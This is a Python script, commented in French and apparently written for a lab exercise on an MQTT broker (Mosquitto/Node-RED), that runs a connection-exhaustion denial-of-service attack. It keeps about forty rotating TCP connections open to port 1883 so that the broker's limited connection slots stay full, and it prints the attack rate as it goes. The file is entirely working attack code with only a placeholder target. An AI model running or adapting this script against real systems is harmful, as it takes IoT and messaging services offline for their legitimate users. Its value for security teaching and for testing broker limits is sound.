import asyncio
import random

# ================= CONFIGURATION =================
TARGET_IP = "VOTRE_IP_BROKER"   # IP du PC Broker (Mosquitto / Node-RED)
TARGET_PORT = 1883           # Port MQTT

NB_CONNEXIONS_ATTAQUANTES = 40   # bien au-dessus de max_connections (15) du broker
MAINTIEN_MIN_S = 0.3             # chaque connexion reste ouverte 0.3 a 0.6s
MAINTIEN_MAX_S = 0.6             # avant de se refermer et d'en rouvrir une nouvelle
# =================================================

compteur_cycles = 0


async def occuper_une_place(id_worker):
    """Ouvre une connexion, la GARDE ouverte un court instant (occupe donc
    reellement une des max_connections places du broker), puis la referme
    et en rouvre une autre tout de suite. Avec assez de workers, les places
    du broker restent presque en permanence toutes occupees."""
    global compteur_cycles
    while True:
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(TARGET_IP, TARGET_PORT),
                timeout=1,
            )
            await asyncio.sleep(random.uniform(MAINTIEN_MIN_S, MAINTIEN_MAX_S))
            writer.close()
            compteur_cycles += 1
        except Exception:
            await asyncio.sleep(0.1)


async def afficheur():
    global compteur_cycles
    while True:
        await asyncio.sleep(1)
        print(f"~{compteur_cycles} cycles connexion/seconde "
              f"({NB_CONNEXIONS_ATTAQUANTES} connexions maintenues en parallele)")
        compteur_cycles = 0


async def main():
    print("ATTAQUE PAR SATURATION DES CONNEXIONS (SYN flood + occupation des slots)...")
    print(f"Cible : {TARGET_IP}:{TARGET_PORT}")
    print(f"{NB_CONNEXIONS_ATTAQUANTES} connexions maintenues en continu, "
          f"chacune {MAINTIEN_MIN_S}-{MAINTIEN_MAX_S}s avant rotation.")
    print("Appuie sur Ctrl+C pour arreter.\n")

    taches = [asyncio.create_task(occuper_une_place(i)) for i in range(NB_CONNEXIONS_ATTAQUANTES)]
    taches.append(asyncio.create_task(afficheur()))
    await asyncio.gather(*taches)


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\nAttaque arretee.")